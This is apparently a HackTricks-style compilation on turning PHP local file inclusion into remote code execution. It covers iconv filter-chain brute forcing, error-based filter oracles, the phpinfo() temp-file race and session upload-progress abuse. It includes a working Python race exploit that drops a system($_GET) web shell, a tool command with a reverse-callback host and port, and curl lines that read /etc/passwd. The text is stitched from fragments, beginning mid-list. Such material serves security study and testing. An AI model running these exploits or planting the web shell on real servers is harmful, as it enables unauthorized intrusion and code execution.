'NS_4551-2', 'NS_45511', 'NS_45512', 'OS2LATIN1', 'OSF00010001', 'OSF00010002', 'OSF00010003', 'OSF00010004', 'OSF00010005', 'OSF00010006', 'OSF00010007', 'OSF00010008', 'OSF00010009', 'OSF0001000A', 'OSF00010020', 'OSF00010100', 'OSF00010101', 'OSF00010102', 'OSF00010104', 'OSF00010105', 'OSF00010106', 'OSF00030010', 'OSF0004000A', 'OSF0005000A', 'OSF05010001', 'OSF100201A4', 'OSF100201A8', 'OSF100201B5', 'OSF100201F4', 'OSF100203B5', 'OSF1002011C', 'OSF1002011D', 'OSF1002035D', 'OSF1002035E', 'OSF1002035F', 'OSF1002036B', 'OSF1002037B', 'OSF10010001', 'OSF10010004', 'OSF10010006', 'OSF10020025', 'OSF10020111', 'OSF10020115', 'OSF10020116', 'OSF10020118', 'OSF10020122', 'OSF10020129', 'OSF10020352', 'OSF10020354', 'OSF10020357', 'OSF10020359', 'OSF10020360', 'OSF10020364', 'OSF10020365', 'OSF10020366', 'OSF10020367', 'OSF10020370', 'OSF10020387', 'OSF10020388', 'OSF10020396', 'OSF10020402', 'OSF10020417', 'PT', 'PT2', 'PT154', 'R8', 'R9', 'RK1048', 'ROMAN8', 'ROMAN9', 'RUSCII', 'SE', 'SE2', 'SEN_850200_B', 'SEN_850200_C', 'SHIFT-JIS', 'SHIFTJISX0213', 'SHIFT_JIS', 'SHIFT_JISX0213', 'SJIS-OPEN', 'SJIS-WIN', 'SJIS', 'SS636127', 'STRK1048-2002', 'ST_SEV_358-88', 'T.61-8BIT', 'T.61', 'T.618BIT', 'TCVN-5712', 'TCVN', 'TCVN5712-1', 'TCVN5712-1:1993', 'THAI8', 'TIS-620', 'TIS620-0', 'TIS620.2529-1', 'TIS620.2533-0', 'TIS620', 'TS-5881', 'TSCII', 'TURKISH8', 'UCS-2', 'UCS-2BE', 'UCS-2LE', 'UCS-4', 'UCS-4BE', 'UCS-4LE', 'UCS2', 'UCS4', 'UHC', 'UJIS', 'UK', 'UNICODE', 'UNICODEBIG', 'UNICODELITTLE', 'US-ASCII', 'US', 'UTF-7', 'UTF-8', 'UTF-16', 'UTF-16BE', 'UTF-16LE', 'UTF-32', 'UTF-32BE', 'UTF-32LE', 'UTF7', 'UTF8', 'UTF16', 'UTF16BE', 'UTF16LE', 'UTF32', 'UTF32BE', 'UTF32LE', 'VISCII', 'WCHAR_T', 'WIN-SAMI-2', 'WINBALTRIM', 'WINDOWS-31J', 'WINDOWS-874', 'WINDOWS-936', 'WINDOWS-1250', 'WINDOWS-1251', 'WINDOWS-1252', 'WINDOWS-1253', 'WINDOWS-1254', 'WINDOWS-1255', 'WINDOWS-1256', 'WINDOWS-1257', 'WINDOWS-1258', 'WINSAMI2', 'WS2', 'YU');

---

## Improvements (part 3)

$init = " ";
$known = array();

function get_tranform($val, $convs){
    foreach($convs as $conv){
        $val = @iconv($conv[0], $conv[1], $val);
    }
    return $val;
}

function test_value($val, $convs){
    global $known;

    $cleaned = preg_replace('/[^a-zA-Z0-9=\+]/', '', $val);

    if (strlen($cleaned) == 1 && ! in_array($cleaned, $known)){
        $re_check = get_tranform("r", $convs);
        $cleaned2 = preg_replace('/[^a-zA-Z0-9=\+]/', '', $re_check);
        if ($cleaned2 === $cleaned){

            $conv_str = "";
            foreach($convs as $conv){
                $conv_str .= "convert.iconv.".$conv[0].".".$conv[1]."|";
            }
            $conv_str = substr_replace($conv_str ,"", -1);

            $value = @file_get_contents("php://filter/convert.iconv.UTF8.CSISO2022KR|convert.base64-encode|convert.iconv.UTF8.UTF7|$conv_str|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7/resource=php://temp");

            if (strlen($value) > 0) {
                echo "Combination found for letter $cleaned: ";
                array_push($known, $cleaned);
                echo "$conv_str\n";

                if (count($known) == 64){
                    echo "All found\n";
                    exit(0);
                }
            }
        }
    }
}

function find_vals($init_val) {
    global $convs;

    $convs_used = array();
    $current_val = iconv("UTF8", "CSISO2022KR", $init_val);
    array_push($convs_used, array("UTF8", "CSISO2022KR"));

    $current_val2 = "";

    for ($c = 0; $c < 5; $c++){
        $conv1 = $convs[array_rand($convs, 1)];
        $conv2 = $convs[array_rand($convs, 1)];

        if ($conv1 === $conv2){
            continue;
        }

        $new_conv = array($conv1, $conv2);
        array_push($convs_used, $new_conv);

        $current_val2 = get_tranform($current_val, array($new_conv));

        if ($current_val === $current_val2){
            continue;
        }

        $current_val = $current_val2;
        test_value($current_val, $convs_used);
    }
  }

  while(true){
    find_vals($init);
}
?>
```
```

---

## Advanced Filter Chains in Practice — Error-based filter oracles (php_filter_chains_oracle_exploit)

- Chain a memory bomb (e.g., a dozen `convert.iconv.UTF8.UCS-4LE` passes) with `dechunk` so the first leaked base64 digit controls the outcome: if it turns hexadecimal the payload collapses silently, otherwise PHP exhausts memory and throws an error, giving you a 1-bit oracle.
- Query the oracle repeatedly while iconv shuffles (`convert.iconv.UTF16.UTF16BE`, `convert.iconv.UCS-4LE.UCS-4`, etc.) rotate arbitrary base64 digits to the front, letting you read files byte by byte even when nothing is echoed.
- Synacktiv's `php_filter_chains_oracle_exploit` automates the chain, keeps payloads GET-safe, and documents the PHP file primitives (file_get_contents, finfo, hash_file, getimagesize, ...) that you can abuse to pivot from LFI to credentials or staged RCE.

---

## Advanced Filter Chains in Practice — Lightyear digit-set jumps & chunk pruning

- Lightyear builds alternative base64 digit sets via sequences like `convert.iconv.IBM1144.HP-ROMAN8|convert.iconv.IBM1122.IBM1026|convert.iconv.8859_1.IBM037`, turning a chosen digit into a newline; prepend one hexadecimal char, run `dechunk`, and you can jump over arbitrary chunks while keeping payloads URL-length compliant.
- Instead of swapping bytes repeatedly, Lightyear chains several jumps, tracks safe chunk sizes, and closes each leak with a six-query dichotomy tree that halves the candidate digit set, so large files can be dumped via GET parameters without triggering PHP warnings.
- The release ships ready-to-run Python tooling: once you control `include()`, aim it at `/etc/passwd`, PHP session stores, or config files, dump them, then fall back to the base64-prepend method above to craft RCE payloads inside `php://temp` or other write-less sinks.

---

## What to verify in `phpinfo()` before racing

Before sending thousands of requests, extract the values that decide whether the race is realistic:

- `file_uploads`: must be `On`.
- `upload_tmp_dir`: if set, this is the directory your LFI must be able to include. If empty, expect the system default temp directory.
- `upload_max_filesize` and `post_max_size`: the file part plus the full multipart body (payload + MIME boundaries + extra POST fields) must stay below these limits. If the file part exceeds `upload_max_filesize`, expect upload errors or an empty `tmp_name`; if `post_max_size` is exceeded, PHP leaves `$_POST` and `$_FILES` empty, so there is nothing to leak.
- `max_file_uploads`: classic PoCs usually send one real payload file, but some variants add many junk file parts to bloat the response. If you exceed this limit, PHP silently drops later file parts and the upload you expect to race on may never appear in `$_FILES`.
- `max_input_time`: very low values can kill slow or heavily padded uploads before you win the race.
- `enable_post_data_reading`: if `Off`, PHP won’t populate `$_POST`/`$_FILES`, so phpinfo() can be reachable while `tmp_name` never appears.
- `open_basedir`: if enabled, your vulnerable include path still needs to be able to reach the temp directory shown in `tmp_name`.
- `output_buffering`: `4096` is a common/default size and is why many PoCs read in 4KB chunks, but this value can differ.
- `zlib.output_compression`, `output_handler`, and any framework-level buffering: these reduce the chance of seeing `tmp_name` early enough.
- `Server API`: useful to decide how much buffering may exist between PHP and you (`apache2handler` is usually easier to reason about than `fpm-fcgi` behind a reverse proxy).

If the page does not show `$_FILES`, make sure you are really sending a `multipart/form-data` request with an actual file part. PHP only populates `tmp_name` for upload fields that were parsed. Also verify the script is not calling `phpinfo()` with flags that omit `INFO_VARIABLES` (for example `phpinfo(INFO_MODULES)`), because that exposes phpinfo without dumping EGPCS/`$_FILES`.

---

## Parsing edge cases in modern PHP

- PHP 8.1+ may also show `$_FILES['<field>']['full_path']`. That value is submitted by the browser and may describe a client-side path or directory upload; it is not the server temp file you must include. For this technique, always extract `tmp_name`.
- If the upload field name is an array (`f[]`) or the browser submits multiple/directory uploads, `tmp_name` can itself be an array. Old regexes that only expect `[tmp_name] => /tmp/phpXXXX` will miss cases like `[tmp_name] => Array ( [0] => /tmp/phpXXXX )`. Either force a single upload field or adapt the parser to grab the first populated array element.
- PHP 8.4 adds `request_parse_body()`, which can populate `$_POST`/`$_FILES` for `multipart/form-data` requests on verbs such as `PUT` or `PATCH`. The classic phpinfo() race is still usually a `POST`, but if a debug/helper endpoint explicitly calls `request_parse_body()` before `phpinfo()`, the same leak can exist on non-POST routes as well.

---

## Minimal Python 3 PoC (socket-based)

The snippet below focuses on the critical parts and is easier to adapt than the legacy Python2 script. Customize HOST, PHPSCRIPT (phpinfo endpoint), LFIPATH (path to the LFI sink), and PAYLOAD.

```python
#!/usr/bin/env python3
import html
import re
import socket
import threading
from urllib.parse import quote

HOST = 'target.local'
PORT = 80
PHPSCRIPT = '/phpinfo.php'
LFIPATH = '/vuln.php?file=%s'  # sprintf-style where %s will be the tmp path
THREADS = 10

PAYLOAD = (
    "<?php echo 'HT_RACE_OK'; "
    "file_put_contents('/tmp/.p.php', '<?php system($_GET[\"x\"]); ?>'); ?>\r\n"
)
BOUND = '---------------------------7dbff1ded0714'
PADDING = 'A' * 6000
REQ1_DATA = (f"--{BOUND}\r\n"
             f"Content-Disposition: form-data; name=\"f\"; filename=\"a.txt\"\r\n"
             f"Content-Type: text/plain\r\n\r\n{PAYLOAD}\r\n--{BOUND}--\r\n")

REQ1 = (f"POST {PHPSCRIPT}?a={PADDING} HTTP/1.1\r\n"
        f"Host: {HOST}\r\nCookie: sid={PADDING}; o={PADDING}\r\n"
        f"User-Agent: {PADDING}\r\nAccept-Language: {PADDING}\r\nPragma: {PADDING}\r\n"
        f"Content-Type: multipart/form-data; boundary={BOUND}\r\n"
        f"Content-Length: {len(REQ1_DATA)}\r\n\r\n{REQ1_DATA}")

pat = re.compile(r"\\[tmp_name\\]\\s*=>\\s*([^\\s<]+)")

def race_once():
    s1 = socket.socket()
    s2 = socket.socket()
    s1.settimeout(5)
    s2.settimeout(5)
    try:
        s1.connect((HOST, PORT))
        s2.connect((HOST, PORT))
        s1.sendall(REQ1.encode())
        buf = b''
        tmp = None
        while len(buf) < 2_000_000:
            chunk = s1.recv(4096)
            if not chunk:
                break
            buf += chunk
            decoded = html.unescape(buf.decode(errors='ignore'))
            m = pat.search(decoded)
            if m:
                tmp = m.group(1)
                break
        if not tmp:
            return False

        lfi_path = LFIPATH % quote(tmp, safe='/')
        req = (f"GET {lfi_path} HTTP/1.1\r\nHost: {HOST}\r\n"
               "Connection: close\r\n\r\n")
        s2.sendall(req.encode())
        response = b''
        while b'HT_RACE_OK' not in response and len(response) < 1_000_000:
            chunk = s2.recv(4096)
            if not chunk:
                break
            response += chunk
        return b'HT_RACE_OK' in response
    except (OSError, socket.timeout):
        return False
    finally:
        s1.close()
        s2.close()

if __name__ == '__main__':
    hit = threading.Event()

    def worker():
        while not hit.is_set():
            if not race_once():
                continue
            print('[+] Won the race, payload dropped as /tmp/.p.php')
            hit.set()
            return

    ts = [threading.Thread(target=worker) for _ in range(THREADS)]
    [t.start() for t in ts]
    [t.join() for t in ts]
```

---

## Useful public tooling

If you want a ready-made wrapper instead of adapting the minimal PoC, a modern option is `lfito_rce`, which exposes knobs that are commonly needed in real targets (`--phpinfo`, `--threads`, `--end` for suffixes such as `%00`, and multiple payload styles). Treat these wrappers as starting points: check the regex against the raw phpinfo() response and update it if the target prints HTML-encoded arrows, array-style `tmp_name` values, or extra buffering/compression artifacts.

```bash
python lfito_rce.py -l 'http://target/lfi.php?file=' -i 'http://target/phpinfo.php' --lhost 10.10.14.2 --lport 4444 -t 16 -e ''
```

---

## Troubleshooting

- You never see tmp_name: Ensure you really POST multipart/form-data to phpinfo(). phpinfo() prints $_FILES only when an upload field was present and the page includes `INFO_VARIABLES`. If the script uses limited flags (for example `phpinfo(INFO_MODULES)`) or `enable_post_data_reading` is `Off`, `tmp_name` won’t appear.
- `$_FILES` turns empty as soon as you add more body padding: You likely exceeded `post_max_size`. Remember that the multipart body size includes boundaries and extra POST fields, not only the raw payload.
- The request parses but there is no usable temp file: Check `upload_max_filesize` and the upload error fields; an oversized file part can be rejected even if the overall body stayed below `post_max_size`.
- `tmp_name` appears only at the very end of the response: This is usually a buffering problem, not a PHP-version problem. Large `output_buffering` values, `zlib.output_compression`, userland output handlers, or reverse-proxy/FastCGI buffering can delay the phpinfo() body until the upload request is almost done.
- You only get reliable streaming in a lab, not through the real site: A CDN, WAF, or reverse proxy may be buffering the upstream response. If you have multiple routes to the same app, prefer the most direct origin path.
- The classic 4096-byte offset logic misses the leak: Treat 4096 as a starting point derived from common `output_buffering` defaults, not as a universal constant. Parse incrementally and stop as soon as `tmp_name` is complete.
- Your parser lands on `full_path` or `[tmp_name] => Array`: Ignore `full_path` (client-supplied metadata) and adapt the parser to extract the first real `tmp_name` value.
- The temp file is included but your shell dies immediately: Use a tiny stager that writes a second file, because the uploaded temp file will still be deleted when the original request ends.
- Output doesn’t flush early: Increase padding, add more large headers, or send multiple concurrent requests. Some SAPIs/buffers won’t flush until larger thresholds; adjust accordingly.
- LFI path blocked by open_basedir or chroot: You must point the LFI to an allowed path or switch to a different LFI2RCE vector.
- Temp directory not /tmp: phpinfo() prints the full absolute tmp_name path; use that exact path in the LFI.

---

## Practical notes for modern stacks

- This technique is still reproducible in modern lab environments; for example, Vulhub keeps a demonstrator on PHP 7.2. In practice, success tends to depend more on output buffering and proxying than on a phpinfo-specific patch level.
- `flush()` and `implicit_flush` only influence PHP's own output layer. They do not guarantee that a FastCGI gateway, reverse proxy, browser, or intermediary will release partial chunks immediately.
- Recent Python 3 wrappers are useful mostly because they parameterize temp directories/request endings and use incremental regex parsing instead of fixed offsets; the exploitation primitive is still the same phpinfo() race.
- If the target is `fpm-fcgi` behind Nginx/Apache proxying, think in layers: PHP buffer, PHP output handlers/compression, FastCGI buffering, then proxy buffering. The race only works if enough of the phpinfo() response escapes that chain before request shutdown deletes the temp file.

---

## Defensive notes

- Never expose phpinfo() in production. If needed, restrict by IP/auth and remove after use.
- Keep file_uploads disabled if not required. Otherwise, restrict upload_tmp_dir to a path not reachable by include() in the application and enforce strict validation on any include/require paths.
- Treat any LFI as critical; even without phpinfo(), other LFI→RCE paths exist.

---

## Related HackTricks techniques



---

## **PHP File uploads**

When PHP receives a `multipart/form-data` POST containing a file upload, it stores the body in a temporary file. Application code can persist it with `move_uploaded_file()`; otherwise PHP removes it at the end of the request. The exploit races an LFI against that cleanup.

> [!TIP]
> **Security Alert: Attackers, aware of the temporary files' location, might exploit a Local File Inclusion vulnerability to execute code by accessing the file during upload.**

The challenge for unauthorized access lies in predicting the temporary file's name, which is intentionally randomized.

---

## **PHP File uploads** — Exploitation on GNU/Linux Systems

On GNU/Linux, temporary names have substantially more entropy, so direct name brute force is generally impractical; other disclosure or race primitives may still expose the pathname.

---

## Basic Info

With an LFI, PHP's upload-progress feature can create a session file even when the application did not otherwise start a session and `session.auto_start=Off`. This requires `session.upload_progress.enabled=On`, a multipart upload containing the configured progress field (normally `PHP_SESSION_UPLOAD_PROGRESS`), and a controllable session identifier.

```bash
$ curl http://127.0.0.1/ -H 'Cookie: PHPSESSID=iamorange'
$ ls -a /var/lib/php/sessions/
. ..
$ curl http://127.0.0.1/ -H 'Cookie: PHPSESSID=iamorange' -d 'PHP_SESSION_UPLOAD_PROGRESS=blahblahblah'
$ ls -a /var/lib/php/sessions/
. ..
$ curl http://127.0.0.1/ -H 'Cookie: PHPSESSID=iamorange' -F 'PHP_SESSION_UPLOAD_PROGRESS=blahblahblah'  -F 'file=@/etc/passwd'
$ ls -a /var/lib/php/sessions/
. .. sess_iamorange

In the last example the session will contain the string blahblahblah
```

The progress value becomes part of serialized session data. If the LFI can include that session file while it exists, attacker-controlled PHP code in the value may execute.

> [!TIP]
> PHP defaults `session.upload_progress.cleanup` to `On`, so progress data is removed as soon as the upload is processed. Exploitation is therefore a race unless cleanup has been disabled.

---

## Basic Info — The CTF

In the [**original CTF**](https://blog.orange.tw/posts/2018-10-hitcon-ctf-2018-one-line-php-challenge/) where this technique is described, winning the race was not enough: the loaded content also needed to start with the string `@<?php`.

The default `session.upload_progress.prefix` adds `upload_progress_` before the attacker-controlled key in the serialized session data, producing content such as `upload_progress_controlledcontentbyattacker`.

The trick to **remove the initial prefix** was to **base64encode the payload 3 times** and then decode it via `convert.base64-decode` filters, this is because when **base64 decoding PHP will remove the weird characters**, so after 3 times **only** the **payload** **sent** by the attacker will **remain** (and then the attacker can control the initial part).

More information is available in the original writeup and the final exploit.\
Another writeup in [https://spyclub.tech/2018/12/21/one-line-and-return-of-one-line-php-writeup/](https://spyclub.tech/2018/12/21/one-line-and-return-of-one-line-php-writeup/)
